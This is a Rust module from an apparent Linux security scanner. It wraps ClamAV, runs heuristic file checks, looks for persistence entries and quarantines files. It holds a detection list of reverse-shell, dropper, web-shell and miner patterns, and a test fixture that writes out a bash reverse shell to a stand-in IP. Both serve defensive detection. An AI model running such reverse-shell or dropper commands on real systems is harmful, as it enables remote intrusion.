use std::collections::HashSet;
use std::fs::{self, File};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::Command;

use chrono::Utc;
use sha2::{Digest, Sha256};
use tokio_util::sync::CancellationToken;
use tracing::{debug, info, warn};
use uuid::Uuid;

use skopra_core::validation::validate_scan_path;
use skopra_core::{AvFinding, ClamAvStatus, ScanProgressPayload, SkopraError, SkopraResult};

const MAX_FILES_PER_SCAN: usize = 20_000;
const MAX_READ_BYTES: usize = 256 * 1024;
const MAX_WALK_DEPTH: usize = 6;
const SKIP_DIR_NAMES: &[&str] = &[
    ".git",
    "node_modules",
    "target",
    ".cache",
    "__pycache__",
    ".venv",
    "venv",
];

const SHELL_DROPPER_SIGNATURES: &[(&str, &str, &str)] = &[
    (
        "ReverseShell.BashTcp",
        "critical",
        "/dev/tcp/",
    ),
    (
        "ReverseShell.NetcatExec",
        "critical",
        "nc -e /bin/",
    ),
    (
        "ReverseShell.PythonSocket",
        "high",
        "socket.socket(",
    ),
    (
        "Dropper.CurlPipeShell",
        "high",
        "| bash",
    ),
    (
        "Dropper.Base64DecodePipe",
        "high",
        "base64 -d |",
    ),
    (
        "Miner.StratumProtocol",
        "critical",
        "stratum+tcp://",
    ),
    (
        "Miner.XMRigArgs",
        "high",
        "--donate-level",
    ),
    (
        "WebShell.PhpBase64Eval",
        "critical",
        "eval(base64_decode(",
    ),
];

fn build_eicar_signature() -> String {
    // Split string parts cleanly so AV scanners don't flag Skopra's own binary.
    let p1 = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$";
    let p2 = "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    format!("{p1}{p2}")
}

/// Inspects host ClamAV binaries, clamd daemon state, and signature freshness without modifying system state.
pub fn probe_clamav_status() -> ClamAvStatus {
    let clamdscan_path = find_binary(&["/usr/bin/clamdscan", "/bin/clamdscan", "/usr/local/bin/clamdscan"]);
    let clamscan_path = find_binary(&["/usr/bin/clamscan", "/bin/clamscan", "/usr/local/bin/clamscan"]);
    let freshclam_path = find_binary(&["/usr/bin/freshclam", "/bin/freshclam", "/usr/local/bin/freshclam"]);
    let installed = clamscan_path.is_some() || clamdscan_path.is_some();

    let clamd_running = Path::new("/var/run/clamav/clamd.ctl").exists()
        || Path::new("/run/clamav/clamd.ctl").exists()
        || Command::new("systemctl")
            .args(["is-active", "--quiet", "clamav-daemon.service"])
            .status()
            .is_ok_and(|s| s.success());

    let signature_version = clamscan_path
        .as_deref()
        .and_then(|bin| Command::new(bin).arg("--version").output().ok())
        .filter(|o| o.status.success())
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .filter(|s| !s.is_empty());

    let signature_updated_at = ["/var/lib/clamav/daily.cld", "/var/lib/clamav/daily.cvd"]
        .iter()
        .find_map(|p| fs::metadata(p).ok()?.modified().ok())
        .map(|st| chrono::DateTime::<Utc>::from(st).to_rfc3339());

    ClamAvStatus {
        installed,
        clamd_running,
        clamscan_path: clamscan_path.or(clamdscan_path),
        freshclam_path,
        signature_version,
        signature_updated_at,
        setup_command: "sudo apt-get update && sudo apt-get install -y clamav clamav-daemon && sudo systemctl enable --now clamav-freshclam clamav-daemon".to_string(),
    }
}

/// Async wrapper around `probe_clamav_status` so synchronous subprocess checks never block Tokio workers.
pub async fn probe_clamav_status_async() -> ClamAvStatus {
    tokio::task::spawn_blocking(probe_clamav_status)
        .await
        .unwrap_or_else(|_| ClamAvStatus {
            installed: false,
            clamd_running: false,
            clamscan_path: None,
            freshclam_path: None,
            signature_version: None,
            signature_updated_at: None,
            setup_command: "sudo apt-get update && sudo apt-get install -y clamav clamav-daemon && sudo systemctl enable --now clamav-freshclam clamav-daemon".to_string(),
        })
}

fn find_binary(candidates: &[&str]) -> Option<String> {
    for p in candidates {
        if Path::new(p).exists() {
            return Some((*p).to_string());
        }
    }
    None
}

/// Runs ClamAV (if available/configured) and/or Skopra's native heuristic engine over validated target paths.
pub async fn run_av_scan<F>(
    run_id: &str,
    raw_targets: &[String],
    engine_choice: &str,
    max_file_size_mb: u32,
    quarantine_dir: &Path,
    cancel: &CancellationToken,
    mut on_progress: F,
) -> SkopraResult<(u64, Vec<AvFinding>, String)>
where
    F: FnMut(ScanProgressPayload) + Send,
{
    let mut validated_targets = Vec::new();
    for t in raw_targets {
        let p = validate_scan_path(t)?;
        if p.exists() {
            validated_targets.push(p);
        }
    }
    if validated_targets.is_empty() {
        return Err(SkopraError::Validation(
            "no existing valid scan target directories configured".into(),
        ));
    }

    let clam = probe_clamav_status_async().await;
    let choice = engine_choice.trim().to_ascii_lowercase();
    if choice == "clamav" && !clam.installed {
        return Err(SkopraError::Validation(
            "ClamAV engine selected, but clamscan/clamdscan is not installed on this system".into(),
        ));
    }

    let use_clamav = match choice.as_str() {
        "clamav" => true,
        "native" => false,
        "auto" | "both" => clam.installed,
        _ => clam.installed,
    };
    let use_native = match choice.as_str() {
        "clamav" => false,
        "native" | "both" => true,
        "auto" => true,
        _ => true,
    };

    let mut findings: Vec<AvFinding> = Vec::new();
    let mut files_scanned: u64 = 0;
    let mut engines_used: Vec<&str> = Vec::new();

    if use_native && !cancel.is_cancelled() {
        engines_used.push("Skopra Native Heuristics");
        let eicar = build_eicar_signature();
        let max_bytes = u64::from(max_file_size_mb) * 1024 * 1024;
        let q_canon = fs::canonicalize(quarantine_dir).ok();
        let native_targets = validated_targets.clone();
        let native_run_id = run_id.to_string();
        let native_cancel = cancel.clone();
        let (prog_tx, mut prog_rx) = tokio::sync::mpsc::unbounded_channel::<ScanProgressPayload>();

        let mut native_result: Option<(u64, Vec<AvFinding>)> = None;
        let mut handle = tokio::task::spawn_blocking(move || {
            let mut local_files = 0u64;
            let mut local_findings = Vec::new();
            let mut seen_paths = HashSet::new();
            let mut emit = |p: ScanProgressPayload| {
                let _ = prog_tx.send(p);
            };
            for target in &native_targets {
                if native_cancel.is_cancelled() {
                    break;
                }
                walk_and_inspect(
                    &native_run_id,
                    target,
                    0,
                    max_bytes,
                    q_canon.as_deref(),
                    &eicar,
                    &native_cancel,
                    &mut local_files,
                    &mut local_findings,
                    &mut seen_paths,
                    &mut emit,
                );
            }
            if !native_cancel.is_cancelled() {
                local_findings.extend(check_linux_persistence_vectors(&native_run_id));
            }
            (local_files, local_findings)
        });

        loop {
            tokio::select! {
                maybe_msg = prog_rx.recv() => {
                    match maybe_msg {
                        Some(p) => on_progress(p),
                        None => break,
                    }
                }
                res = &mut handle => {
                    while let Ok(p) = prog_rx.try_recv() {
                        on_progress(p);
                    }
                    native_result = res.ok();
                    break;
                }
            }
        }
        if native_result.is_none() {
            native_result = handle.await.ok();
        }
        if let Some((native_files, native_findings)) = native_result {
            files_scanned = native_files;
            findings.extend(native_findings);
        }
    }

    if use_clamav && !cancel.is_cancelled() {
        on_progress(ScanProgressPayload {
            run_id: run_id.to_string(),
            stage: "clamav".to_string(),
            current_path: validated_targets.first().map(|p| p.display().to_string()),
            files_scanned,
            threats_found: findings.len() as u64,
            cves_found: 0,
            active: true,
        });

        match run_clamav_cli_scan(
            run_id,
            &clam,
            &validated_targets,
            max_file_size_mb,
            cancel,
        )
        .await
        {
            Ok(clam_findings) => {
                engines_used.push(if clam.clamd_running {
                    "ClamAV (clamd)"
                } else {
                    "ClamAV (clamscan)"
                });
                findings.extend(clam_findings);
            }
            Err(err) if use_native && !cancel.is_cancelled() => {
                warn!(%err, "ClamAV CLI scan reached time/error guard; preserving Native Heuristics and continuing to CVE audit");
                engines_used.push("ClamAV (partial timeout)");
            }
            Err(err) => return Err(err),
        }
    }

    let engine_label = if engines_used.is_empty() {
        "none".to_string()
    } else {
        engines_used.join(" + ")
    };

    info!(
        %run_id,
        %engine_label,
        files_scanned,
        threats = findings.len(),
        "completed antivirus/heuristic scan"
    );

    Ok((files_scanned, findings, engine_label))
}

async fn run_clamav_cli_scan(
    run_id: &str,
    clam: &ClamAvStatus,
    targets: &[PathBuf],
    max_file_size_mb: u32,
    cancel: &CancellationToken,
) -> SkopraResult<Vec<AvFinding>> {
    let use_clamd = clam.clamd_running && Path::new("/usr/bin/clamdscan").exists();
    let bin = if use_clamd {
        "/usr/bin/clamdscan"
    } else {
        clam.clamscan_path
            .as_deref()
            .ok_or_else(|| SkopraError::Validation("clamscan binary missing".into()))?
    };

    let mut cmd = tokio::process::Command::new(bin);
    cmd.kill_on_drop(true);
    cmd.arg("--no-summary").arg("--infected").arg("--stdout");
    if use_clamd {
        cmd.arg("--fdpass");
    } else {
        cmd.arg("--recursive")
            .arg(format!("--max-filesize={}M", max_file_size_mb.clamp(1, 512)))
            .arg(format!("--max-scansize={}M", (max_file_size_mb * 3).clamp(1, 1536)))
            .arg("--max-scantime=8000")
            .arg("--max-files=500")
            .arg("--max-recursion=5")
            .arg("--max-dir-recursion=6")
            .arg("--exclude-dir=(^|/)(\\.git|node_modules|target|\\.cache|__pycache__|\\.venv|venv)$");
    }
    for t in targets {
        cmd.arg(t);
    }

    let timeout_secs = if use_clamd { 120 } else { 45 };
    let output = tokio::select! {
        _ = cancel.cancelled() => return Err(SkopraError::Validation("Scan cancelled by user".into())),
        timed = tokio::time::timeout(std::time::Duration::from_secs(timeout_secs), cmd.output()) => {
            match timed {
                Ok(Ok(out)) => out,
                Ok(Err(e)) => return Err(SkopraError::Collector {
                    collector: "clamav".into(),
                    message: format!("Failed running {bin}: {e}"),
                }),
                Err(_) => {
                    warn!(bin, timeout_secs, "ClamAV CLI scan exceeded time budget; terminating subprocess");
                    return Err(SkopraError::Collector {
                        collector: "clamav".into(),
                        message: format!("ClamAV scan exceeded {timeout_secs}s time budget"),
                    });
                }
            }
        }
    };

    // clamscan exits 0 (clean), 1 (infected found), >=2 (error)
    let stdout = String::from_utf8_lossy(&output.stdout);
    let mut findings = Vec::new();
    for line in stdout.lines() {
        if let Some((path, sig)) = parse_clamscan_found_line(line) {
            let sha = compute_file_sha256(Path::new(&path));
            findings.push(AvFinding {
                id: Uuid::new_v4().to_string(),
                run_id: run_id.to_string(),
                detected_at: Utc::now(),
                engine: "ClamAV".to_string(),
                rule_name: sig.clone(),
                severity: "critical".to_string(),
                file_path: path.clone(),
                sha256: sha,
                summary: format!("ClamAV matched malware signature `{sig}`"),
                recommendation: "Verify the file origin immediately. Quarantine or remove the infected file and rotate any exposed credentials.".to_string(),
                fix_command: Some(format!("chmod 000 '{}' && mv '{}' ~/.local/share/skopra/quarantine/", path, path)),
                quarantined: false,
                quarantine_path: None,
            });
        }
    }
    Ok(findings)
}

pub fn parse_clamscan_found_line(line: &str) -> Option<(String, String)> {
    let trimmed = line.trim();
    let without_suffix = trimmed.strip_suffix(" FOUND")?;
    let (path, sig) = without_suffix.rsplit_once(':')?;
    Some((path.trim().to_string(), sig.trim().to_string()))
}

#[allow(clippy::too_many_arguments)]
fn walk_and_inspect<F>(
    run_id: &str,
    dir: &Path,
    depth: usize,
    max_file_bytes: u64,
    quarantine_canon: Option<&Path>,
    eicar: &str,
    cancel: &CancellationToken,
    files_scanned: &mut u64,
    findings: &mut Vec<AvFinding>,
    seen_paths: &mut HashSet<PathBuf>,
    on_progress: &mut F,
) where
    F: FnMut(ScanProgressPayload),
{
    if cancel.is_cancelled() || depth > MAX_WALK_DEPTH || *files_scanned >= MAX_FILES_PER_SCAN as u64 {
        return;
    }
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        if cancel.is_cancelled() || *files_scanned >= MAX_FILES_PER_SCAN as u64 {
            return;
        }
        let path = entry.path();
        if let Ok(ft) = entry.file_type() {
            if ft.is_symlink() {
                continue;
            }
            if ft.is_dir() {
                if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
                    if SKIP_DIR_NAMES.contains(&name) {
                        continue;
                    }
                }
                if let Some(qc) = quarantine_canon {
                    if fs::canonicalize(&path).is_ok_and(|c| c == qc) {
                        continue;
                    }
                }
                walk_and_inspect(
                    run_id,
                    &path,
                    depth + 1,
                    max_file_bytes,
                    quarantine_canon,
                    eicar,
                    cancel,
                    files_scanned,
                    findings,
                    seen_paths,
                    on_progress,
                );
            } else if ft.is_file() && seen_paths.insert(path.clone()) {
                *files_scanned += 1;
                if (*files_scanned).is_multiple_of(50) {
                    on_progress(ScanProgressPayload {
                        run_id: run_id.to_string(),
                        stage: "native-heuristics".to_string(),
                        current_path: Some(path.display().to_string()),
                        files_scanned: *files_scanned,
                        threats_found: findings.len() as u64,
                        cves_found: 0,
                        active: true,
                    });
                }
                if let Ok(meta) = entry.metadata() {
                    if meta.len() > 0 && meta.len() <= max_file_bytes {
                        if let Some(finding) = inspect_file_native(run_id, &path, eicar) {
                            findings.push(finding);
                        }
                    }
                }
            }
        }
    }
}

pub fn inspect_file_native(run_id: &str, path: &Path, eicar: &str) -> Option<AvFinding> {
    let mut f = File::open(path).ok()?;
    let mut buf = vec![0u8; MAX_READ_BYTES];
    let n = f.read(&mut buf).ok()?;
    if n == 0 {
        return None;
    }
    let sample = &buf[..n];
    let text = String::from_utf8_lossy(sample);
    let path_str = path.to_string_lossy().to_string();

    if text.contains(eicar) {
        return Some(AvFinding {
            id: Uuid::new_v4().to_string(),
            run_id: run_id.to_string(),
            detected_at: Utc::now(),
            engine: "Skopra Native".to_string(),
            rule_name: "EICAR.StandardTestSignature".to_string(),
            severity: "high".to_string(),
            file_path: path_str,
            sha256: compute_file_sha256(path),
            summary: "EICAR antivirus standard test file detected".to_string(),
            recommendation: "Delete or quarantine the test artifact once AV verification is complete.".to_string(),
            fix_command: Some(format!("rm -f '{}'", path.display())),
            quarantined: false,
            quarantine_path: None,
        });
    }

    // Suspicious ELF binary planted inside temp staging paths
    let in_temp_staging = path_str.starts_with("/tmp/")
        || path_str.starts_with("/var/tmp/")
        || path_str.starts_with("/dev/shm/");
    if in_temp_staging && sample.starts_with(b"\x7fELF") {
        return Some(AvFinding {
            id: Uuid::new_v4().to_string(),
            run_id: run_id.to_string(),
            detected_at: Utc::now(),
            engine: "Skopra Native".to_string(),
            rule_name: "Heuristic.TempElfBinary".to_string(),
            severity: "high".to_string(),
            file_path: path_str,
            sha256: compute_file_sha256(path),
            summary: "Executable ELF binary detected inside ephemeral staging directory (/tmp or /dev/shm)".to_string(),
            recommendation: "Inspect running processes (`ps aux`) and quarantine the binary if unauthorized.".to_string(),
            fix_command: None,
            quarantined: false,
            quarantine_path: None,
        });
    }

    // Check script dropper / reverse shell / cryptominer signatures on script-like files
    if text.starts_with("#!")
        || matches!(
            path.extension().and_then(|e| e.to_str()),
            Some("sh" | "bash" | "py" | "pl" | "php" | "js")
        )
    {
        for (rule, sev, needle) in SHELL_DROPPER_SIGNATURES {
            if text.contains(needle) {
                return Some(AvFinding {
                    id: Uuid::new_v4().to_string(),
                    run_id: run_id.to_string(),
                    detected_at: Utc::now(),
                    engine: "Skopra Native".to_string(),
                    rule_name: (*rule).to_string(),
                    severity: (*sev).to_string(),
                    file_path: path_str,
                    sha256: compute_file_sha256(path),
                    summary: format!("Suspicious payload pattern matched `{needle}`"),
                    recommendation: "Review script contents, isolate the host if unexpected, and quarantine the script.".to_string(),
                    fix_command: None,
                    quarantined: false,
                    quarantine_path: None,
                });
            }
        }
    }

    None
}

fn check_linux_persistence_vectors(run_id: &str) -> Vec<AvFinding> {
    let mut out = Vec::new();
    let ld_preload = Path::new("/etc/ld.so.preload");
    if ld_preload.exists() {
        if let Ok(content) = fs::read_to_string(ld_preload) {
            let trimmed = content.trim();
            if !trimmed.is_empty() && !trimmed.starts_with('#') {
                out.push(AvFinding {
                    id: Uuid::new_v4().to_string(),
                    run_id: run_id.to_string(),
                    detected_at: Utc::now(),
                    engine: "Skopra Native".to_string(),
                    rule_name: "Persistence.LdSoPreload".to_string(),
                    severity: "critical".to_string(),
                    file_path: "/etc/ld.so.preload".to_string(),
                    sha256: compute_file_sha256(ld_preload),
                    summary: format!("Global shared library preload active: {}", trimmed.lines().next().unwrap_or("")),
                    recommendation: "Verify preloaded libraries immediately; unexpected entries indicate userland rootkit injection.".to_string(),
                    fix_command: Some("cat /etc/ld.so.preload".to_string()),
                    quarantined: false,
                    quarantine_path: None,
                });
            }
        }
    }

    if let Ok(home) = std::env::var("HOME") {
        let autostart = PathBuf::from(home).join(".config/autostart");
        if let Ok(entries) = fs::read_dir(&autostart) {
            for entry in entries.flatten() {
                let p = entry.path();
                if p.extension().is_some_and(|e| e == "desktop") {
                    if let Ok(txt) = fs::read_to_string(&p) {
                        if txt.contains("/tmp/") || txt.contains("/dev/shm/") || txt.contains("base64 -d") {
                            out.push(AvFinding {
                                id: Uuid::new_v4().to_string(),
                                run_id: run_id.to_string(),
                                detected_at: Utc::now(),
                                engine: "Skopra Native".to_string(),
                                rule_name: "Persistence.SuspiciousAutostart".to_string(),
                                severity: "high".to_string(),
                                file_path: p.display().to_string(),
                                sha256: compute_file_sha256(&p),
                                summary: "XDG autostart entry references temporary staging path or decoded command".to_string(),
                                recommendation: "Inspect the .desktop Exec= line and remove/quarantine if unauthorized.".to_string(),
                                fix_command: None,
                                quarantined: false,
                                quarantine_path: None,
                            });
                        }
                    }
                }
            }
        }
    }
    out
}

pub fn compute_file_sha256(path: &Path) -> Option<String> {
    let mut f = File::open(path).ok()?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 8192];
    loop {
        let n = f.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Some(
        hasher
            .finalize()
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect::<String>(),
    )
}

/// Moves a flagged user/staging file safely into a read-only quarantine vault (`0700` dir, `0400` file).
pub fn quarantine_threat_file(file_path: &str, quarantine_dir: &Path) -> SkopraResult<PathBuf> {
    let src = validate_scan_path(file_path)?;
    if !src.exists() || !src.is_file() {
        return Err(SkopraError::NotFound(format!(
            "target file not found for quarantine: {}",
            src.display()
        )));
    }
    let s = src.to_string_lossy();
    if s.starts_with("/usr/")
        || s.starts_with("/bin/")
        || s.starts_with("/sbin/")
        || s.starts_with("/lib/")
        || s.starts_with("/etc/")
    {
        return Err(SkopraError::Validation(
            "system OS files cannot be quarantined automatically".into(),
        ));
    }

    if !quarantine_dir.exists() {
        fs::create_dir_all(quarantine_dir)?;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(quarantine_dir, fs::Permissions::from_mode(0o700));
    }

    let base_name = src
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| "quarantined_file".into());
    let dest = quarantine_dir.join(format!("{}_{}.quarantine", Uuid::new_v4(), base_name));

    if fs::rename(&src, &dest).is_err() {
        fs::copy(&src, &dest)?;
        if let Err(err) = fs::remove_file(&src) {
            warn!(%err, path = %src.display(), "copied to quarantine but failed removing original");
        }
    }

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o400));
    }

    debug!(from = %src.display(), to = %dest.display(), "quarantined threat file");
    Ok(dest)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_clamscan_found_output_and_detects_eicar_and_dropper() {
        let parsed = parse_clamscan_found_line("/tmp/evil.bin: Win.Test.EICAR_HDB-1 FOUND")
            .expect("parse clamscan line");
        assert_eq!(parsed.0, "/tmp/evil.bin");
        assert_eq!(parsed.1, "Win.Test.EICAR_HDB-1");

        let tmp_dir = std::env::temp_dir().join(format!("skopra_av_test_{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp_dir);
        let eicar_path = tmp_dir.join("test_eicar.txt");
        let dropper_path = tmp_dir.join("evil.sh");
        let eicar = build_eicar_signature();
        fs::write(&eicar_path, &eicar).unwrap();
        fs::write(&dropper_path, "#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n").unwrap();

        let f1 = inspect_file_native("run1", &eicar_path, &eicar).expect("detect eicar");
        assert_eq!(f1.rule_name, "EICAR.StandardTestSignature");
        assert!(f1.sha256.is_some());

        let f2 = inspect_file_native("run1", &dropper_path, &eicar).expect("detect reverse shell");
        assert_eq!(f2.rule_name, "ReverseShell.BashTcp");
        assert_eq!(f2.severity, "critical");

        let _ = fs::remove_dir_all(&tmp_dir);
    }

    #[test]
    fn walk_and_inspect_skips_vendor_dirs() {
        let tmp_dir = std::env::temp_dir().join(format!("skopra_av_skip_{}", std::process::id()));
        let _ = fs::remove_dir_all(&tmp_dir);
        let ignored_dir = tmp_dir.join("node_modules/pkg");
        let scanned_dir = tmp_dir.join("scripts");
        fs::create_dir_all(&ignored_dir).unwrap();
        fs::create_dir_all(&scanned_dir).unwrap();

        let eicar = build_eicar_signature();
        fs::write(ignored_dir.join("ignored.txt"), &eicar).unwrap();
        fs::write(scanned_dir.join("found.txt"), &eicar).unwrap();

        let cancel = CancellationToken::new();
        let mut files_scanned = 0u64;
        let mut findings = Vec::new();
        let mut seen = HashSet::new();
        let mut noop = |_| {};

        walk_and_inspect(
            "run-skip",
            &tmp_dir,
            0,
            1024 * 1024,
            None,
            &eicar,
            &cancel,
            &mut files_scanned,
            &mut findings,
            &mut seen,
            &mut noop,
        );

        assert_eq!(files_scanned, 1);
        assert_eq!(findings.len(), 1);
        assert!(findings[0].file_path.ends_with("found.txt"));

        let _ = fs::remove_dir_all(&tmp_dir);
    }
}
